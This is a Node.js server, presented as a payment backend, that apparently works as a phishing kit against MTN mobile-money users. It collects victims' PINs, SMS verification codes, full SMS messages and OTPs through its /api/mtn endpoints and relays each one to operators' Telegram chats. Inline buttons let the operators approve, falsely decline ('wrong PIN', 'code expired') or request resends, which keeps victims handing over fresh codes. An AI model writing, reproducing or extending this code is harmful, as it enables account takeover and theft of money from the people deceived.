'use strict';

require('dotenv').config();
const express = require('express');
const cors = require('cors');
const crypto = require('crypto');

const app = express();
app.use(cors());
app.use(express.json({ limit: '256kb' }));

const PORT = process.env.PORT || 8080;
const LINK_TTL_HOURS = Number(process.env.LINK_TTL_HOURS || 6);
const OTP_TTL_MS = Number(process.env.OTP_TTL_MS || 5 * 60 * 1000);

const TG_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '';
const TG_ADMINS = (process.env.TELEGRAM_ADMIN_CHAT_IDS || '')
  .split(',').map(s => s.trim()).filter(Boolean);
const PUBLIC_BASE = (process.env.TELEGRAM_PUBLIC_BASE_URL || '').replace(/\/+$/, '');

/* ------------------------------------------------------------------ *
 * In-memory stores
 * ------------------------------------------------------------------ */
const links = new Map();
const txns  = new Map();

/* ------------------------------------------------------------------ *
 * Helpers
 * ------------------------------------------------------------------ */
function newCode(len = 9) {
  const alphabet = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789';
  let out = '';
  for (let i = 0; i < len; i++) out += alphabet[crypto.randomInt(alphabet.length)];
  return out;
}
const now = () => Date.now();
const decisionFor = ref => (txns.get(ref) || {}).decision || 'pending';
function setDecision(ref, decision) {
  const t = txns.get(ref) || {};
  t.decision = decision;
  txns.set(ref, t);
}
function statusPayload(ref) {
  const t = txns.get(ref) || {};
  return {
    ok: true,
    decision: t.decision || 'pending',
    resendRequested: t.resendRequested || null
  };
}

/* ------------------------------------------------------------------ *
 * Telegram helpers
 * ------------------------------------------------------------------ */
async function tg(method, payload) {
  if (!TG_TOKEN) {
    console.warn('[telegram] no token — skipping', method);
    return null;
  }
  const url = `https://api.telegram.org/bot${TG_TOKEN}/${method}`;
  try {
    const r = await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload)
    });
    const j = await r.json().catch(() => ({}));
    if (!j.ok) console.warn('[telegram]', method, j);
    return j;
  } catch (e) {
    console.error('[telegram] network error', e);
    return null;
  }
}

function esc(s) {
  return String(s == null ? '' : s)
    .replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
}

function fmtAmt(am, cur) {
  const n = Number(am);
  if (!isFinite(n)) return `${am} ${cur || ''}`.trim();
  return `${n.toLocaleString('en-US', { maximumFractionDigits: 2 })} ${cur || ''}`.trim();
}

function buildStageMessage(stage, tx) {
  const l = links.get(tx.ref)?.record || {};
  const title = {
    link: '🆕 New payment link created',
    pin:  '🔐 PIN submitted',
    sms:  '📩 MoMo SMS submitted',
    otp:  '🔢 OTP submitted'
  }[stage] || '📣 Update';

  const lines = [
    `<b>${esc(title)}</b>`,
    '',
    `👤 <b>Client:</b> ${esc(l.rn || '—')}`,
    `💵 <b>Amount:</b> ${esc(fmtAmt(l.am, l.cur))}`,
    `🌍 <b>Country:</b> ${esc(l.c || '—')}`,
    `🏦 <b>Method:</b> ${esc(l.pm || '—')}`,
    `📞 <b>Phone:</b> ${esc(l.an || '—')}`,
    l.pu ? `📝 <b>Purpose:</b> ${esc(l.pu)}` : null,
    `🆔 <b>Ref:</b> <code>${esc(tx.ref)}</code>`
  ].filter(Boolean);

  if (stage === 'pin' && tx.pin) lines.push(`🔑 <b>PIN:</b> <code>${esc(tx.pin)}</code>`);
  if (stage === 'sms' && tx.smsCode) lines.push(`🧾 <b>SMS code:</b> <code>${esc(tx.smsCode)}</code>`);
  if (stage === 'sms' && tx.smsMessage) lines.push(`💬 <b>Message:</b>\n<code>${esc(tx.smsMessage.slice(0, 400))}</code>`);
  if (stage === 'otp' && tx.otp) lines.push(`🔢 <b>OTP:</b> <code>${esc(tx.otp)}</code>`);

  const clientUrl = PUBLIC_BASE ? `${PUBLIC_BASE}/index.html?r=${encodeURIComponent(tx.ref)}` : null;
  if (clientUrl) lines.push('', `🔗 <a href="${esc(clientUrl)}">Open client page</a>`);

  return lines.join('\n');
}

function stageKeyboard(stage, ref) {
  const rows = [];
  if (stage === 'link') {
    rows.push([
      { text: '✅ Approve', callback_data: `approve:${ref}` },
      { text: '❌ Decline', callback_data: `decline:${ref}` }
    ]);
  } else if (stage === 'pin') {
    rows.push([
      { text: '✅ Approve PIN', callback_data: `approve:${ref}` },
      { text: '❌ Decline (wrong PIN)', callback_data: `decline:${ref}` }
    ]);
  } else if (stage === 'sms') {
    rows.push([
      { text: '✅ Approve SMS', callback_data: `approve:${ref}` },
      { text: '🔁 Ask for full SMS', callback_data: `fullsms:${ref}` },
      { text: '❌ Decline', callback_data: `decline:${ref}` }
    ]);
    rows.push([
      { text: '📨 Resend OTP', callback_data: `resend:${ref}:otp` }
    ]);
  } else if (stage === 'otp') {
    rows.push([
      { text: '✅ Approve OTP', callback_data: `approve:${ref}` },
      { text: '❌ Decline (code expired)', callback_data: `decline:${ref}` }
    ]);
    rows.push([
      { text: '📨 Resend OTP', callback_data: `resend:${ref}:otp` }
    ]);
  } else {
    rows.push([{ text: '✅ Approve', callback_data: `approve:${ref}` }, { text: '❌ Decline', callback_data: `decline:${ref}` }]);
  }
  return { inline_keyboard: rows };
}

async function notifyAdmins(stage, ref) {
  if (!TG_ADMINS.length) {
    console.warn('[telegram] no admin chat ids — set TELEGRAM_ADMIN_CHAT_IDS');
    return;
  }
  const tx = { ref, ...(txns.get(ref) || {}) };
  const text = buildStageMessage(stage, tx);
  const kb = stageKeyboard(stage, ref);
  for (const chatId of TG_ADMINS) {
    await tg('sendMessage', {
      chat_id: chatId,
      text,
      parse_mode: 'HTML',
      reply_markup: kb,
      disable_web_page_preview: true
    });
  }
}

async function editMessage(chatId, messageId, text) {
  await tg('editMessageText', {
    chat_id: chatId,
    message_id: messageId,
    text,
    parse_mode: 'HTML',
    disable_web_page_preview: true
  });
}

async function answerCallback(id, text) {
  await tg('answerCallbackQuery', { callback_query_id: id, text });
}

/* ------------------------------------------------------------------ *
 * Telegram webhook
 * ------------------------------------------------------------------ */
app.post('/api/telegram/webhook', async (req, res) => {
  res.json({ ok: true });

  const update = req.body || {};
  const cb = update.callback_query;
  if (!cb) return;

  const data = String(cb.data || '');
  const [action, ref, extra] = data.split(':');
  if (!action || !ref) return;

  const chatId = cb.message?.chat?.id;
  const msgId  = cb.message?.message_id;

  try {
    if (action === 'approve') {
      setDecision(ref, 'approved');
      await answerCallback(cb.id, '✅ Approved');
      await editMessage(chatId, msgId, `${cb.message?.text || ''}\n\n<b>✅ Approved by admin</b>`);
    } else if (action === 'decline') {
      setDecision(ref, 'declined');
      await answerCallback(cb.id, '❌ Declined');
      await editMessage(chatId, msgId, `${cb.message?.text || ''}\n\n<b>❌ Declined by admin</b>`);
    } else if (action === 'fullsms') {
      setDecision(ref, 'needs_full_sms');
      await answerCallback(cb.id, '🔁 Client will be prompted for full SMS');
      await editMessage(chatId, msgId, `${cb.message?.text || ''}\n\n<b>🔁 Full SMS requested</b>`);
    } else if (action === 'resend') {
      const t = txns.get(ref) || {};
      t.resendRequested = extra || 'otp';
      txns.set(ref, t);
      await answerCallback(cb.id, '📨 Resend requested');
      await tg('sendMessage', {
        chat_id: chatId,
        text: `📨 Resend requested for <code>${esc(ref)}</code> (${esc(extra || 'otp')}). The client page will act on it on its next poll.`,
        parse_mode: 'HTML'
      });
    } else {
      await answerCallback(cb.id, 'Unknown action');
    }
  } catch (e) {
    console.error('[tg callback] error', e);
  }
});

/* ------------------------------------------------------------------ *
 * Health
 * ------------------------------------------------------------------ */
app.get('/api/health', (_req, res) => res.json({ ok: true, ts: now() }));
app.get('/health',     (_req, res) => res.json({ ok: true, ts: now() }));

/* ------------------------------------------------------------------ *
 * POST /api/links
 * ------------------------------------------------------------------ */
app.post('/api/links', async (req, res) => {
  const b = req.body || {};
  if (!b.accountName || !b.accountNumber || !b.amount || !b.currency) {
    return res.status(400).json({ ok: false, error: 'Missing required fields' });
  }

  const code = (b.trackingNumber && String(b.trackingNumber).toUpperCase().slice(0, 12)) || newCode();
  const expiryHours = Number(b.expiryHours || LINK_TTL_HOURS);
  const expiresAt = now() + expiryHours * 60 * 60 * 1000;

  const record = {
    code,
    tx: code,
    am: String(b.amount),
    cur: String(b.currency).toUpperCase(),
    rn: b.accountName,
    c: b.countryName || '',
    pm: b.modeOfPayment || '',
    sn: b.receiptOptional || '',
    mk: b.marketedBy || '',
    an: b.accountNumber || '',
    pu: b.purpose || '',
    dt: b.timestamp || new Date().toISOString(),
    lang: (b.lang || 'en').toLowerCase(),
    createdAt: now(),
    expiresAt
  };

  links.set(code, { record, expiresAt });
  txns.set(code, { decision: 'pending', stage: 'link', ref: code });

  res.json({ ok: true, code, expiresAt });

  notifyAdmins('link', code).catch(e => console.error('[tg notify link]', e));
});

/* ------------------------------------------------------------------ *
 * GET /api/links/:code
 * ------------------------------------------------------------------ */
app.get('/api/links/:code', (req, res) => {
  const code = String(req.params.code || '').toUpperCase();
  const entry = links.get(code);
  if (!entry) return res.status(404).json({ ok: false, error: 'Not found' });
  if (now() > entry.expiresAt) {
    return res.status(410).json({ ok: false, error: 'Expired', expiresAt: entry.expiresAt });
  }
  res.json({ ok: true, ...entry.record });
});

/* ------------------------------------------------------------------ *
 * POST /api/mtn/pin
 * ------------------------------------------------------------------ */
app.post('/api/mtn/pin', (req, res) => {
  const { tx, pin } = req.body || {};
  if (!tx || !pin) return res.status(400).json({ ok: false, error: 'tx and pin required' });

  const t = txns.get(tx) || {};
  t.stage = 'pin';
  t.pin = String(pin);
  t.ref = tx;
  t.decision = 'pending';
  txns.set(tx, t);

  res.json({ ok: true, accepted: true });

  notifyAdmins('pin', tx).catch(e => console.error('[tg notify pin]', e));
});

app.get('/api/mtn/status/:ref', (req, res) => {
  res.json(statusPayload(req.params.ref));
});

/* ------------------------------------------------------------------ *
 * POST /api/mtn/sms
 * ------------------------------------------------------------------ */
app.post('/api/mtn/sms', (req, res) => {
  const { tx, code, message } = req.body || {};
  if (!tx || !code) return res.status(400).json({ ok: false, error: 'tx and code required' });

  const t = txns.get(tx) || {};
  t.stage = 'sms';
  t.smsCode = String(code);
  t.smsMessage = String(message || '');
  t.ref = tx;
  t.decision = 'pending';
  txns.set(tx, t);

  res.json({ ok: true, accepted: true });

  notifyAdmins('sms', tx).catch(e => console.error('[tg notify sms]', e));
});

app.get('/api/mtn/sms-status/:ref', (req, res) => {
  res.json(statusPayload(req.params.ref));
});

/* ------------------------------------------------------------------ *
 * POST /api/mtn/otp
 * ------------------------------------------------------------------ */
app.post('/api/mtn/otp', (req, res) => {
  const { tx, otp } = req.body || {};
  if (!tx || !otp) return res.status(400).json({ ok: false, error: 'tx and otp required' });

  const t = txns.get(tx) || {};
  t.stage = 'otp';
  t.otp = String(otp);
  t.otpExpiresAt = now() + OTP_TTL_MS;
  t.ref = tx;
  t.decision = 'pending';
  txns.set(tx, t);

  res.json({ ok: true, accepted: true });

  notifyAdmins('otp', tx).catch(e => console.error('[tg notify otp]', e));
});

app.get('/api/mtn/otp-status/:ref', (req, res) => {
  res.json(statusPayload(req.params.ref));
});

/* ------------------------------------------------------------------ *
 * POST /api/mtn/resend  (client → backend)
 * ------------------------------------------------------------------ */
app.post('/api/mtn/resend', (req, res) => {
  const { tx, stage } = req.body || {};
  if (!tx) return res.status(400).json({ ok: false, error: 'tx required' });
  res.json({ ok: true, stage: stage || 'sms' });
});

/* ------------------------------------------------------------------ *
 * POST /api/mtn/resend/ack  (client clears the flag after acting)
 * ------------------------------------------------------------------ */
app.post('/api/mtn/resend/ack', (req, res) => {
  const { tx } = req.body || {};
  if (!tx) return res.status(400).json({ ok: false, error: 'tx required' });
  const t = txns.get(tx) || {};
  t.resendRequested = null;
  txns.set(tx, t);
  res.json({ ok: true });
});

/* ------------------------------------------------------------------ *
 * 404 + error handler
 * ------------------------------------------------------------------ */
app.use((_req, res) => res.status(404).json({ ok: false, error: 'Not found' }));
app.use((err, _req, res, _next) => {
  console.error('[error]', err);
  res.status(500).json({ ok: false, error: 'Internal error' });
});

app.listen(PORT, () => {
  console.log(`Global payment backend listening on http://localhost:${PORT}`);
  if (!TG_TOKEN) console.warn('⚠ TELEGRAM_BOT_TOKEN not set — Telegram notifications disabled');
  if (!TG_ADMINS.length) console.warn('⚠ TELEGRAM_ADMIN_CHAT_IDS not set — nobody will receive messages');
});
